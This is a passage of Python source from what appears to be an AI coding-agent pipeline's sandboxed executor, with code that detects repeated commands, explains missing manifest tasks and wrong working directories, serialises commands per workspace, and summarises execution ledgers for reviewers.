1 time(s)", "2 time(s)", ... "8 time(s)" - and the stage ran the command again
after every one. Eight notices, eight ignored, sixteen wasted round trips
counting the model calls that read them.

So it escalates, exactly as `aeb1e3a` escalated the repeated *read*: a notice
first, and when the notice is not heeded, the thing is withheld. Three because
that is what reads use, and because two identical results are an accident while
four is a habit.

The guard is `nothing has been written since`, which is what makes this safe for
a legitimate edit-test loop: a write re-arms the command immediately. A stage
that is genuinely making changes never meets this.

A search is withheld like any other command: with nothing written since, it
would only give the same answer again. Its "no match" (exit 1) is never counted
here, since only passes are; `_ran_and_answered` gives that its own note.
"""


def _the_stage_running_now() -> str:
    """The stage making this call, or "" outside a graph run. Never raises."""
    try:
        from app.observability.transcript import _stage_from_config

        return _stage_from_config("")
    except Exception:  # noqa: BLE001 - bookkeeping only
        return ""


def succeeded_this_way_before(
    repo_root: str, command: Sequence[str], working_directory: str | None = None
) -> int:
    """How many times this exact command has already succeeded, unchanged.

    The counterpart to `failed_this_way_before`, and by volume the larger of
    the two leaks. A command that failed at least tells the agent something is
    wrong; a command that *passed* and is run again returns the identical
    output, and the agent reads that as new evidence and runs it once more.

    Measured on one run's `specialist_ui_ux_1`: `node -c
    task-manager/app.js` run eleven times inside eight seconds, every one exit
    0 with empty stdout and stderr, and no write between any of them - eleven
    model round trips to learn the same nothing. The same run's
    `specialist_backend_0` ran `node task-manager/verify_main.mjs` four times
    for four byte-identical reports. Worse on one run, whose
    `test_round_0` ran one passing `node --test todo-app/app.test.mjs`
    twenty-eight times; that run died in the recursion limit.

    Nothing told any of them, because the only check on this path asked
    whether the command had *failed* before. Verification that has already
    passed is finished, and the agent's next move is to answer, not to re-run.

    Counted from the run's own ledger, and - exactly as on the failure side -
    only from runs with nothing written since, so a specialist that edits the
    file under test and re-runs is told nothing.
    """
    argv = [str(part) for part in command]
    try:
        entries = read_execution_ledger(repo_root, by_the_agents=True)
    except Exception:  # noqa: BLE001 - a hint must never fail the command
        return 0
    entries = [e for e in entries if _same_invocation(e, argv, working_directory)]
    # Only the passes this stage was shown. The refusal and the note both say
    # "you already have the answer", which is true of a pass this stage ran and
    # false of one another stage ran. One run's `defect_fix_1_1` was told to
    # reproduce its defect, asked for `npm test`, and was refused because
    # three earlier stages had passed it - output it had never seen. It spent
    # some twenty calls on `cat`, `read_command_output` with a stage name as the
    # reference, and a delete it was refused, hunting for that output. Outside a
    # run there is no stage, and every entry counts as before.
    stage = _the_stage_running_now()
    if stage:
        entries = [e for e in entries if e.get("stage") == stage]
    passes = [
        entry
        for entry in entries
        if True
        and (
            _as_exit_code(entry.get("returncode")) == 0
            # A search that found nothing ran perfectly well, and repeating it
            # is the same waste as repeating one that found something.
            or _ran_and_answered(argv, _as_exit_code(entry.get("returncode")))
        )
    ]
    if not passes:
        return 0
    return sum(
        1
        for entry in passes
        if not _written_since(repo_root, entry.get("at"), working_directory)
    )



def refused_this_way_before(
    repo_root: str, command: Sequence[str], working_directory: str | None = None
) -> int:
    """How many times this exact command has already been refused this run.

    No `_written_since` gate, and that is the whole point. A failing test can
    be fixed by editing the file it runs, so a write clears what came before;
    a command the allowlist refuses is refused for what it *is*, and no edit
    anywhere in the workspace will change that.

    Measured on one run's `specialist_backend_0`: `node -e "const pkg =
    require(...)"` refused at 23:44:29 with a message naming the way round
    (put the code in a file, run the file, remove it), and sent again
    unchanged at 23:44:41. The agent had edited and deleted files in between,
    which is exactly why the write gate must not apply here - it would have
    called that a fresh situation and said nothing.
    """
    argv = [str(part) for part in command]
    try:
        entries = read_execution_ledger(repo_root, by_the_agents=True)
    except Exception:  # noqa: BLE001 - a hint must never fail the command
        return 0
    return sum(
        1
        for entry in entries
        if _same_invocation(entry, argv, working_directory)
        and entry.get("error")
        and _as_exit_code(entry.get("returncode")) is None
    )


def _is_a_standing_refusal(
    command: Sequence[str], role_name: str, repo_root: str | Path | None = None
) -> bool:
    """Whether the allowlist refuses this command for what it is.

    Asked of `validate_command` rather than sniffed from the error text or
    recorded by tagging each of the eight places that can return an error -
    the tagging version is the "reached twelve of thirteen" mistake this
    codebase has made four times. `validate_command` is a pure function of
    argv, role and the stack pinned in the workspace, none of which changes
    while a command runs, so asking it again is deterministic and cheap.

    This deliberately says no to a timeout and to a sandbox that would not
    start. Those are not properties of the command: an edit can end an
    infinite loop, and a busy machine frees up.
    """
    try:
        validate_command(command, role_name, repo_root)
    except CommandNotAllowed:
        return True
    except Exception:  # noqa: BLE001 - unknown means "not a standing refusal"
        return False
    return False


#: One command at a time per workspace.
#:
#: Parallel execution mode fans a milestone's specialists out to run at once,
#: and they share one workspace. Measured on one run, the first parallel
#: run: three specialists issued `npm install` in `simple-to-do-list-app` at
#: 04:54:23, to the second, and npm tore its own tree apart -
#:
#:     npm error code ENOTEMPTY
#:     npm error syscall rmdir
#:     npm error path simple-to-do-list-app/node_modules/playwright-core/lib/vit...
#:
#: - then two of them ran `npm test` together at 04:55:29, where a Playwright
#: `webServer` binds one port and a runner writes one `test-results/`.
#:
#: Linear mode could not produce this: one stage ran at a time, which is the
#: assumption every tool in this package was written under. Nothing about the
#: commands is wrong, and no allowlist or category can fix it - the fault is two
#: of them at once in one directory.
#:
#: Serialising *every* command rather than only the ones known to collide, for
#: two reasons. The set that collides is not knowable up front: installs tear at
#: `node_modules`, test runners bind ports and share output directories, builds
#: write one `dist/`, and a formatter rewrites files another command is reading.
#: And it costs almost nothing here - what parallel mode is for is the model
#: calls, which take 9 to 13 seconds each and number in the hundreds, against a
#: handful of commands per milestone.
#:
#: Held across the checks as well as the run, which is what turns the collision
#: into saved work: the second `npm install` now sees the first one's ledger
#: entry and `succeeded_this_way_before` withholds it instead of repeating it.
_WORKSPACE_COMMAND_LOCKS: dict[str, threading.Lock] = {}
_LOCK_REGISTRY = threading.Lock()


def _the_lock_for(repo_root: str) -> threading.Lock:
    """The one lock for this workspace, created on first use."""
    key = os.path.realpath(str(repo_root))
    with _LOCK_REGISTRY:
        lock = _WORKSPACE_COMMAND_LOCKS.get(key)
        if lock is None:
            lock = threading.Lock()
            _WORKSPACE_COMMAND_LOCKS[key] = lock
        return lock


#: How many places one note names a file of the same name. Past a handful the
#: note is longer than the correction it is asking for.
MAX_PLACES_NAMED = 3

#: An argument that names a file: a last segment with a short extension. A flag
#: is never a path, and a bare directory or a glob cannot be resolved this way.
_NAMES_A_FILE = re.compile(r"^[^-][\w./+-]*\.[A-Za-z0-9]{1,6}$")


def _where_the_files_it_named_actually_are(
    repo_root: str,
    command: Sequence[str],
    working_directory: str | None = None,
) -> str:
    """For a command that failed, where the files it named are, or "".

    A failed command's own arguments say what it was looking for, and the
    workspace says where that is. Nothing put the two together, so a command
    run from the wrong directory got advice about the command instead of the
    location.

    Measured live on one run's `specialist_ui_ux_4`, four calls in 36
    seconds:

        09:00:16  node --test main.test.js storage.test.js   wd=(none)  exit 1
        09:00:19  node --test main.test.js storage.test.js   wd=the project  exit 1
        09:00:38  node --test main.test.js                   wd=(none)  exit 1
        09:00:44  node --test main.test.js                   wd=(none)  exit 1
        09:00:52  node --test main.test.js                   wd=(none)  exit 1

    Every one of the wd-less calls answered `Could not find 'main.test.js'`,
    and the repeat note fired correctly on the last two - "already failed 1
    time(s) ... change the command, or change the file it runs". Both of those
    are the wrong move: the command was right and the file was fine. It was in
    the project directory, which the second call had already used and which the
    workspace could have named at the first failure.

    Reads the command's arguments rather than the runner's error text, so it is
    not about any one runner: `node --test x.test.js`, `pytest tests/x.py`,
    `go test ./x_test.go`, `javac Main.java` and `ruby spec/x_spec.rb` all name
    what they could not find in the same place, as an argument.

    Never raises, and says nothing at all unless it can name somewhere real.
    """
    try:
        base = _resolve_a_working_directory(repo_root, working_directory)
        wanted: list[str] = []
        for argument in [str(part) for part in command][1:]:
            if not _NAMES_A_FILE.match(argument):
                continue
            if os.path.exists(os.path.join(base, argument)):
                continue
            if argument not in wanted:
                wanted.append(argument)
        if not wanted:
            return ""

        # One walk for every missing argument, pruning as it descends. A failed
        # command is a bad moment to pay for a full `node_modules` listing.
        by_name: dict[str, list[str]] = {name: [] for name in wanted}
        basenames = {os.path.basename(name): name for name in wanted}
        for directory, subdirectories, files in os.walk(repo_root):
            subdirectories[:] = [
                name
                for name in subdirectories
                if name not in IGNORED_DIRECTORIES
                and name not in _RUNNER_OUTPUT_DIRECTORIES
            ]
            for name in files:
                argument = basenames.get(name)
                if argument is None:
                    continue
                found = by_name[argument]
                if len(found) < MAX_PLACES_NAMED:
                    found.append(
                        os.path.relpath(os.path.join(directory, name), repo_root)
                    )
    except Exception:  # noqa: BLE001 - a hint must never fail the command
        return ""

    parts: list[str] = []
    for argument, places in by_name.items():
        if not places:
            continue
        where = ", ".join(sorted(places))
        parts.append(
            f"`{argument}` is not in the directory this ran in, but a file of "
            f"that name is at {where}. Either pass that path or set "
            f"`working_directory` to the directory holding it."
        )
    return " ".join(parts)


#: How many task names one note lists. A project with fifty make targets does
#: not need all of them to answer "which one runs the tests".
MAX_TASKS_NAMED = 12

#: Task names that read as "run this project's suite". Only for these does the
#: note add that the gates measure the suite by this command - said about a
#: `build` script it would be false.
_A_TEST_TASK = frozenset({"test", "tests", "check", "checks", "spec", "specs",
                          "verify", "unit", "ci"})

#: A package manager's own subcommands, which are never a task the project
#: defined. Without these, a failed `pnpm install` would be reported as an
#: undefined script.
_NOT_A_TASK = frozenset({
    "install", "i", "ci", "add", "remove", "rm", "uninstall", "update", "up",
    "upgrade", "outdated", "audit", "list", "ls", "link", "unlink", "why",
    "exec", "dlx", "create", "init", "publish", "pack", "login", "logout",
    "whoami", "config", "cache", "help", "version", "view", "info", "search",
    "prune", "dedupe", "fund", "doctor", "rebuild", "explain", "import",
    "licenses", "set", "get", "store", "patch", "deploy", "env", "x", "run",
    "task", "workspace", "workspaces", "bin", "root", "ping", "access", "team",
    "owner", "star", "unstar", "token", "adduser", "hook", "org", "profile",
    "shrinkwrap", "completion", "edit", "docs", "repo", "bugs", "diff",
})


def _keys_of_a_json_table(text: str, *tables: str) -> list[str]:
    """The keys of the first of `tables` this JSON document has as an object.

    Raises for a document that is not an object at all, so that "this manifest
    cannot be read" stays distinct from "it declares nothing": a manifest that
    is a JSON array is its own reported problem, and saying it declares no
    scripts would be describing it as valid.
    """
    document = json.loads(text)
    if not isinstance(document, dict):
        raise ValueError("a manifest is an object")
    for table in tables:
        section = document.get(table)
        if isinstance(section, dict):
            return [str(key) for key in section]
    return []


def _scripts_in_a_package_json(text: str) -> list[str]:
    return _keys_of_a_json_table(text, "scripts")


def _a_task_declared_at_the_top_level(text: str, task: str) -> bool:
    """Whether a manifest declares `task` outside its `scripts` table.

    A manifest of `{"test": "node --test ./tests"}` is answered by `npm test`
    with `Missing script: "test"`, which is true and reads as though the name
    were absent. It is present, one level too high, and that is a different
    correction from adding it. Seen in the stored workspaces of one run.
    """
    try:
        document = json.loads(text)
    except ValueError:
        return False
    return isinstance(document, dict) and isinstance(document.get(task), str)


def _tasks_in_a_deno_manifest(text: str) -> list[str]:
    return _keys_of_a_json_table(text, "tasks")


#: A make target: a name at the start of a line followed by a colon. `:=` is an
#: assignment and `.PHONY` and friends are directives, not targets.
_A_MAKE_TARGET = re.compile(r"^([A-Za-z0-9][\w.%/-]*)\s*:(?!=)", re.MULTILINE)

#: A just recipe, which may declare parameters before its colon.
_A_JUST_RECIPE = re.compile(r"^([a-zA-Z0-9][\w-]*)(?:\s+[^:\n]*)?:(?!=)", re.MULTILINE)

#: A rake task, in either quoting style, with or without a dependency list.
_A_RAKE_TASK = re.compile(r"^\s*(?:task|multitask)\s+[:\'\"]([\w:-]+)", re.MULTILINE)

#: A tox environment or a nox session.
_A_TOX_ENV = re.compile(r"^\[testenv:([^\]]+)\]", re.MULTILINE)
_A_NOX_SESSION = re.compile(r"^def\s+(\w+)\s*\(", re.MULTILINE)


def _targets_in_a_makefile(text: str) -> list[str]:
    return [name for name in _A_MAKE_TARGET.findall(text) if not name.startswith(".")]


def _recipes_in_a_justfile(text: str) -> list[str]:
    return list(_A_JUST_RECIPE.findall(text))


def _tasks_in_a_rakefile(text: str) -> list[str]:
    return list(_A_RAKE_TASK.findall(text))


def _envs_in_a_tox_config(text: str) -> list[str]:
    return [name.strip() for name in _A_TOX_ENV.findall(text)]


def _sessions_in_a_noxfile(text: str) -> list[str]:
    return list(_A_NOX_SESSION.findall(text))


def _scripts_in_a_pyproject(text: str) -> list[str]:
    """Every script table pyproject is used to declare tasks in."""
    document = tomllib.loads(text)
    tool = document.get("tool") or {}
    names: list[str] = []
    for table in (
        document.get("project", {}).get("scripts"),
        (tool.get("poetry") or {}).get("scripts"),
        (tool.get("pdm") or {}).get("scripts"),
        (tool.get("taskipy") or {}).get("tasks"),
        (tool.get("rye") or {}).get("scripts"),
        (tool.get("uv") or {}).get("scripts"),
    ):
        if isinstance(table, dict):
            names.extend(str(key) for key in table)
    environments = ((tool.get("hatch") or {}).get("envs") or {})
    if isinstance(environments, dict):
        for environment in environments.values():
            scripts = (environment or {}).get("scripts")
            if isinstance(scripts, dict):
                names.extend(str(key) for key in scripts)
    return names


#: The manifests a runner consults for the names it accepts, and how to read
#: the names out. Several runners share one manifest, and one runner can be
#: satisfied by more than one, so this is keyed by the file.
_WHERE_TASKS_ARE_DECLARED: tuple[tuple[tuple[str, ...], Any, str], ...] = (
    (("package.json",), _scripts_in_a_package_json, "scripts"),
    (("deno.json", "deno.jsonc"), _tasks_in_a_deno_manifest, "tasks"),
    (("composer.json",), _scripts_in_a_package_json, "scripts"),
    (("Makefile", "makefile", "GNUmakefile"), _targets_in_a_makefile, "targets"),
    (("justfile", "Justfile", ".justfile"), _recipes_in_a_justfile, "recipes"),
    (("Rakefile", "rakefile"), _tasks_in_a_rakefile, "tasks"),
    (("pyproject.toml",), _scripts_in_a_pyproject, "scripts"),
    (("tox.ini",), _envs_in_a_tox_config, "environments"),
    (("noxfile.py",), _sessions_in_a_noxfile, "sessions"),
)

#: Which manifests each runner would accept a name from, and how it is asked.
#: `after` are the subcommands whose next argument is a task name; a runner with
#: `bare` also takes one as its first argument.
_TASK_RUNNERS: tuple[tuple[str, tuple[str, ...], bool, tuple[str, ...]], ...] = (
    ("npm", ("run", "run-script"), True, ("package.json",)),
    ("yarn", ("run",), True, ("package.json",)),
    ("pnpm", ("run",), True, ("package.json",)),
    ("bun", ("run",), True, ("package.json",)),
    ("deno", ("task",), False, ("deno.json", "deno.jsonc")),
    ("composer", ("run", "run-script"), True, ("composer.json",)),
    ("make", (), True, ("Makefile", "makefile", "GNUmakefile")),
    ("gmake", (), True, ("Makefile", "makefile", "GNUmakefile")),
    ("just", (), True, ("justfile", "Justfile", ".justfile")),
    ("rake", (), True, ("Rakefile", "rakefile")),
    ("pdm", ("run",), False, ("pyproject.toml",)),
    ("rye", ("run",), False, ("pyproject.toml",)),
    ("hatch", ("run",), False, ("pyproject.toml",)),
    ("poetry", ("run",), False, ("pyproject.toml",)),
    ("tox", ("-e",), False, ("tox.ini", "pyproject.toml")),
    ("nox", ("-s", "--session"), False, ("noxfile.py",)),
)


def _the_task_a_command_asked_for(
    command: Sequence[str],
) -> tuple[str, tuple[str, ...]] | None:
    """The task name a command asked a runner to run, and where it is declared.

    Returns None for anything that is not that shape, which is most commands:
    `node --test x.js` names no task, and neither does `pnpm install`.
    """
    parts = [str(part) for part in command]
    if not parts:
        return None
    runner = os.path.basename(parts[0])
    if runner.endswith(".cmd") or runner.endswith(".exe"):
        runner = runner.rsplit(".", 1)[0]
    # `./gradlew`, `npx`, `yarn dlx` and friends delegate, and what they
    # delegate to is not decidable from the argv alone.
    for name, after, bare, manifests in _TASK_RUNNERS:
        if runner != name:
            continue
        arguments = parts[1:]
        for index, argument in enumerate(arguments):
            if argument in after and index + 1 < len(arguments):
                return arguments[index + 1], manifests
            # `-e py311` and `-epy311` are the same request.
            for flag in after:
                if flag.startswith("-") and argument.startswith(flag) and len(argument) > len(flag):
                    return argument[len(flag):].lstrip("="), manifests
        if not bare:
            return None
        for argument in arguments:
            if argument.startswith("-"):
                continue
            if argument in _NOT_A_TASK:
                return None
            return argument, manifests
        return None
    return None


def _the_tasks_this_project_defines(
    repo_root: str,
    command: Sequence[str],
    working_directory: str | None = None,
) -> str:
    """For a command that asked for a task that is not declared, what is, or "".

    A runner asked for a name its manifest does not define answers with its own
    vocabulary and nothing else. The names it *would* accept are in a file in
    the workspace, and nothing put the two together, so a stage that guessed the
    command wrong got the runner's complaint instead of the answer.

    Measured on one run, which failed its first sprint. `package.json` was
    written as `{"type": "module"}` - no `scripts` table at all - and the test
    rounds ran the project's gating command three times:

        test_round_0  npm test  ->  npm error Missing script: "test"
        test_round_1  npm test  ->  npm error Missing script: "test"
        test_round_2  npm test  ->  npm error Missing script: "test"

    Eighteen model turns across the three rounds, and not one of them added the
    script. `npm error Missing script: "test"` does not say that the manifest
    declares nothing, does not say which file it read, and does not say that the
    fix is a line in that file.

    Reads the manifest rather than the runner's error text, so it is not about
    any one runner or language: `npm run build`, `make test`, `just check`,
    `rake spec`, `composer run lint`, `deno task start`, `pdm run test`,
    `tox -e py311` and `nox -s lint` all name a task the same way, and the file
    that declares the accepted names is in the workspace in every case.

    Says nothing when it cannot read a manifest, when the name is defined, or
    when the command names no task - which is most commands. Never raises.
    """
    try:
        asked = _the_task_a_command_asked_for(command)
        if asked is None:
            return ""
        task, manifests = asked

        base = _resolve_a_working_directory(repo_root, working_directory)
        root = os.path.abspath(repo_root)
        readers = {
            name: (reader, noun)
            for names, reader, noun in _WHERE_TASKS_ARE_DECLARED
            for name in names
        }

        # Up from the directory it ran in to the workspace root, which is how
        # every one of these runners looks for its own manifest.
        directory = os.path.abspath(base)
        while True:
            for name in manifests:
                candidate = os.path.join(directory, name)
                if not os.path.isfile(candidate):
                    continue
                reader, noun = readers[name]
                relative = os.path.relpath(candidate, root)
                try:
                    with open(candidate, "r", encoding="utf-8", errors="replace") as handle:
                        text = handle.read()
                    declared = [str(found) for found in reader(text)]
                except Exception:  # noqa: BLE001 - an unreadable manifest is its own problem
                    return ""
                if task in declared:
                    return ""
                return _what_to_say_about_a_missing_task(
                    task, relative, noun, declared,
                    misplaced=_a_task_declared_at_the_top_level(text, task),
                )
            if directory == root or os.path.dirname(directory) == directory:
                return ""
            directory = os.path.dirname(directory)
    except Exception:  # noqa: BLE001 - a hint must never fail the command
        return ""


def _what_to_say_about_a_missing_task(
    task: str,
    manifest: str,
    noun: str,
    declared: Sequence[str],
    misplaced: bool = False,
) -> str:
    """The note for a task a manifest does not declare."""
    gating = ""
    if task.lower() in _A_TEST_TASK:
        gating = (
            " Every gate in this pipeline measures the suite by the project's own "
            "test command, so until that name resolves to something, no number it "
            "reads comes from your tests."
        )
    if misplaced:
        return (
            f"`{manifest}` does declare `{task}`, but at the top level of the "
            f"manifest rather than inside its `{noun}` table, which is the only "
            f"place the runner looks - so the name is there and unreachable. "
            f"Move it into `{noun}`."
            + gating
        )
    if not declared:
        return (
            f"`{manifest}` declares no {noun} at all, so `{task}` cannot resolve "
            f"to anything - the runner is not refusing your command, it has "
            f"nothing to look it up in. Add a `{task}` entry there that runs it."
            + gating
        )
    names = sorted(set(declared))
    shown = ", ".join(f"`{name}`" for name in names[:MAX_TASKS_NAMED])
    if len(names) > MAX_TASKS_NAMED:
        shown += f" and {len(names) - MAX_TASKS_NAMED} more"
    return (
        f"`{task}` is not one of the {noun} `{manifest}` declares. It declares "
        f"{shown}. Either use one of those or add `{task}` to that file."
        + gating
    )


def _a_silent_success(outcome: Dict[str, Any]) -> str:
    """What an exit code of 0 with nothing printed means, or "".

    One run's `specialist_testing_4` ran `npx playwright install chromium` with
    the browser already cached. It exited 0 in a second and printed nothing,
    and the stage sent the identical command four more times - the second
    before any repeat note existed to stop it - until it was refused. A result
    of `{"stdout": "", "stderr": "", "returncode": "0"}` reads as nothing
    having happened, not as success.

    Only for the first silent success: a repeat already gets
    `_note_about_running_this_again`, which says more.
    """
    if _as_exit_code(outcome.get("returncode")) != 0 or outcome.get("error"):
        return ""
    if str(outcome.get("stdout") or "").strip() or str(outcome.get("stderr") or "").strip():
        return ""
    return (
        "It exited 0 and printed nothing, which is success: a command with nothing "
        "to do - a package or browser already installed, a directory already there, "
        "a check that found no problem - usually says nothing. Running it again will "
        "print nothing again; go on to the next step."
    )


def _failures_a_later_sprint_owns(repo_root: str, since: float) -> str:
    """Which of a test command's failures are a later sprint's tests, or "". Never raises.

    See `app.acceptance.sprint_scope`: a builder shown a later sprint's failures
    beside its own, with nothing to tell them apart, built that sprint's work.
    """
    try:
        from app.acceptance import sprint_scope

        return sprint_scope.note_on_failures(repo_root, since)
    except Exception:  # noqa: BLE001 - a note must never fail the command
        return ""


def _note_about_running_this_again(
    repo_root: str,
    command: Sequence[str],
    outcome: Dict[str, Any],
    role_name: str,
    working_directory: str | None = None,
) -> str:
    """What to tell an agent that has just re-run a command unchanged.

    All three branches say the same thing - you already have this result - and
    ask for three different moves. A repeated failure has not changed what is
    broken; a repeated pass has finished and not noticed; a repeated refusal
    will never be allowed and needs a different command entirely.
    """
    exit_code = _as_exit_code(outcome.get("returncode"))
    if exit_code is None:
        if not outcome.get("error") or not _is_a_standing_refusal(
            command, role_name, repo_root
        ):
            return ""
        already = refused_this_way_before(repo_root, command, working_directory)
        if not already:
            return ""
        return (
            f"This exact command has already been refused {already} time(s) in this "
            "run, and it will be refused every time: it is not allowed for what it "
            "is, so no edit to any file will change the answer. Use the alternative "
            "the refusal names, or a different command."
        )
    if _ran_and_answered(command, exit_code):
        already = succeeded_this_way_before(repo_root, command, working_directory)
        if not already:
            return ""
        return (
            f"This exact search has already run {already} time(s) in this run and "
            "nothing has been written since. It exited 1 because it found no "
            "matches - the command worked, the text simply is not there, and "
            "running it again will find nothing again. Search a different file or "
            "a different pattern, or take "
            "\"it is not there\" for the answer and move on."
        )
    if exit_code != 0:
        already = failed_this_way_before(repo_root, command, working_directory)
        if not already:
            return ""
        return (
            f"This exact command has already failed {already} time(s) in this run. "
            "Running it again unchanged will fail again - change the command, or "
            "change the file it runs, before retrying."
        )
    already = succeeded_this_way_before(repo_root, command, working_directory)
    if not already:
        return ""
    return (
        f"This exact command has already passed {already} time(s) in this run and "
        "nothing has been written since, so this output is the one you already "
        "have. Re-running it cannot tell you anything new. This verification is "
        "finished: return your structured answer now, or change a file first if "
        "something is still wrong."
    )

#: The heading of the commands whose last run was on an earlier product, and how a reader is told to take them.
NOT_RUN_SINCE = "Last run before the product changed, and not run since (each outcome is of that earlier product):"
HOW_TO_READ_NOT_RUN_SINCE = (
    "These say how the product stood then, not how it stands now, whether they passed or failed. Do not report one of "
    "these failures as a defect of the product as it is, unless the files you read show it is still there. That one "
    "has not run since is no finding either."
)


def _outcome_of(entry: dict) -> str:
    """How one ledger entry ended, in the words the digest uses."""
    code = entry.get("returncode")
    return "OK" if code == 0 else (f"exit {code}" if code is not None else "refused")


def ran_on_an_earlier_product(entry: dict, product: str) -> bool:
    """Whether a ledger entry is known to have run before the product became `product`; False when either is unknown."""
    return bool(product and entry.get("product") and entry["product"] != product)


def summarise_executions(repo_root: str) -> str:
    """A short digest of what actually ran, for a reviewer or a model.

    Chronological, and then where each command stands now. The second half is
    not a convenience: without it this digest is read as a verdict on the
    product, and it is a record of the work instead.

    One run's milestone reviewer is the case. It was handed

        25 command(s) executed, 4 succeeded:
        ... - [testing_specialist] npm test -> exit 1   (x4)
        ... - [testing_specialist] npm test -> OK

    and wrote a Major finding: "Test execution logs show multiple failures
    (exit 1) across several commands. The test suite does not pass." At that
    moment `npm test` in that workspace exited 0 with `# pass 4 # fail 0`. The
    reading was a fair one of what it was given - a fixed command is
    indistinguishable from a broken one when only the attempts are shown - and
    it sent the milestone back for a defect that did not exist.

    A command that failed and later succeeded has been fixed, and the failures
    are the record of fixing it. That is what the tail now says.

    A command whose last run was on an earlier product is listed apart, pass or
    fail (LF.2613): measured on a right product, a type check that failed, was
    repaired and was never run again was read here as failing now, and shipped
    as a known defect.
    """
    entries = read_execution_ledger(repo_root)
    if not entries:
        return "No commands were executed in this workspace."
    lines = []
    for entry in entries[-40:]:
        argv = " ".join(str(part) for part in entry.get("command") or [])
        lines.append(f"- [{entry.get('role', '?')}] {argv} -> {_outcome_of(entry)}")
    passed = sum(1 for e in entries if e.get("returncode") == 0)

    # Latest wins, insertion order kept, so the list reads in the order the
    # commands were first tried rather than alphabetically.
    from app.acceptance.unstable import code_fingerprint

    product = code_fingerprint(repo_root)
    latest: dict[str, dict] = {}
    for entry in entries:
        argv = " ".join(str(part) for part in entry.get("command") or [])
        if argv:
            latest[argv] = entry
    now, then = [], []
    for argv, entry in latest.items():
        (then if ran_on_an_earlier_product(entry, product) else now).append(f"- {argv} -> {_outcome_of(entry)}")
    standing = "\n".join(now) or "- (none: the product changed after every one of them)"

    return (
        f"{len(entries)} command(s) executed, {passed} succeeded:\n"
        + "\n".join(lines)
        + "\n\nWhere each distinct command stands now, by its most recent run:\n"
        + standing
        + "\n\nJudge the product by this list, not by the attempts above. A "
        "command that failed earlier and succeeded later has been fixed, and "
        "those failures are the record of fixing it, not evidence against the "
        "product. Only a command whose most recent run failed is still failing."
        + (f"\n\n{NOT_RUN_SINCE}\n" + "\n".join(then) + f"\n\n{HOW_TO_READ_NOT_RUN_SINCE}" if then else "")
    )


class SandboxExecutor:
    """Runs an argv list inside a locked-down throwaway container."""

    @staticmethod
    def _resolve_executable(name: str, workspace: str, run_in: str | None = None) -> str | None:
        """Find the binary to run, allowing ones the run installed for itself.

        A real build uses tools it installed: `.venv/bin/pytest`,
        `node_modules/.bin/vite`. Resolving only against PATH would make those
        unreachable and leave the agent unable to run the very things it just
        set up.

        A path is therefore accepted, but only after resolving it inside the
        workspace - otherwise `../../../usr/bin/whatever` would step straight
        past the allowlist, which matches on the basename.
        """
        if os.sep in name or (os.altsep and os.altsep in name):
            root = os.path.realpath(workspace)
            # A relative path is relative to where the command runs, which is
            # what `./scripts/check.sh` means to whoever typed it. The bound is
            # still the workspace root, checked below.
            base = os.path.realpath(run_in) if run_in else root
            # Normalised, not resolved: `..` is collapsed lexically so a path
            # out of the workspace is refused, while a symlink whose *target*
            # sits outside is still allowed. That distinction matters because
            # `python -m venv` builds exactly such a symlink - following it
            # would reject every virtualenv an agent creates for itself.
            #
            # Nothing is lost by permitting it. The role allowlist still matches
            # on the basename, and an agent already runs code it wrote itself
            # every time it does `python app.py`; the allowlist bounds which
            # interpreters exist, not whether the agent's own code runs.
            candidate = os.path.normpath(os.path.join(base, name))
            if candidate != root and not candidate.startswith(root + os.sep):
                raise CommandNotAllowed(
                    f"'{name}' points outside the workspace. Run a tool from the "
                    "workspace or one the environment provides, not a path out of it."
                )
            return candidate if os.access(candidate, os.X_OK) else None
        from app.tools.runtimes import path_for

        # Looked up on the PATH the command will run with, the project's
        # virtualenv first (`_child_environment`): measured on one run, `pytest`
        # in `.venv/bin` was answered "not installed in this environment" five
        # times while the command would have found it.
        search = path_for(workspace, os.environ.get("PATH", ""))
        venv = _the_project_virtualenv(workspace)
        if venv:
            search = os.pathsep.join((venv, search))
        return shutil.which(name, path=search)

    @staticmethod
    def _the_same_path_in_a_project(program: str, workspace: str, run_in: str | None) -> str:
        """The workspace-relative path of a relative program found in a project folder, not where the command runs.

        Measured on one run: a fixer ran `./.venv/bin/python -m pytest` from the workspace root, the virtualenv was
        the project's (`textkit/.venv`), and the refusal said to create one.
        """
        if "/" not in program or os.path.isabs(program):
            return ""
        relative = program[2:] if program.startswith("./") else program
        try:
            for child in sorted(p for p in Path(workspace).iterdir() if p.is_dir() and not p.name.startswith(".")):
                if (run_in or "").strip("./") == child.name:
                    continue
                candidate = child / relative
                if candidate.is_file() and os.access(candidate, os.X_OK):
                    return f"{child.name}/{relative}"
        except OSError:
            return ""
        return ""

    @staticmethod
    def _a_project_binary_off_the_path(name: str, workspace: str, run_in: str | None) -> str:
        """The `node_modules/.bin/<name>` a command's bare name stands for, relative to its folder, or "".

        Measured: a setup declared `["vitest", "run"]`; vitest was installed, the sandbox said it was "not
        installed - run `npm install`", and the setup (which had run it) could not tell what was wrong.
        """
        try:
            base = Path(workspace) / str(run_in or "")
            found = base / "node_modules" / ".bin" / name
            return f"node_modules/.bin/{name}" if "/" not in name and found.exists() else ""
        except (OSError, ValueError):
            return ""

    @classmethod
    def _execute_here(
        cls,
        argv: list[str],
        workspace: str,
        role_name: str,
        category: str,
        timeout: int,
        extra_env: Dict[str, str] | None,
        run_in: str | None = None,
    ) -> Dict[str, Any]:
        """Run a validated command in this container, in the run's workspace.

        The command has already passed the same checks as the container path -
        argv only so there is no shell, exact executable match against the
        role's allowlist, and argument screening for the forms that turn an
        allowed interpreter back into a general one. What differs is only the
        blast radius if something gets through.
        """
        try:
            executable = cls._resolve_executable(argv[0], workspace, run_in)
        except CommandNotAllowed as exc:
            return {"error": str(exc)}
        if executable is None:
            local = cls._a_project_binary_off_the_path(argv[0], workspace, run_in)
            if local:
                return {
                    "error": (
                        f"'{argv[0]}' is installed in the project (`{local}`) but is not on the PATH here, so it is "
                        f"not run by its bare name. Run it as `npx {argv[0]} ...`, or through an npm script "
                        f"(`npm test`, `npm run <script>`)."
                    )
                }
            elsewhere = cls._the_same_path_in_a_project(argv[0], workspace, run_in)
            if elsewhere:
                return {
                    "error": (
                        f"There is no '{argv[0]}' where this command runs ({run_in or 'the workspace root'}); "
                        f"the project's is `{elsewhere}`. Run it from the project: the same command with "
                        f"`working_directory` set to `{elsewhere.split('/', 1)[0]}`. Nothing needs installing."
                    )
                }
            return {
                "error": (
                    f"'{argv[0]}' is not installed in this environment. Install it into "
                    "the workspace first (for example `python -m venv .venv` then "
                    "`.venv/bin/pip install ...`, or `npm install`), or ask for a tool "
                    "the image already provides."
                )
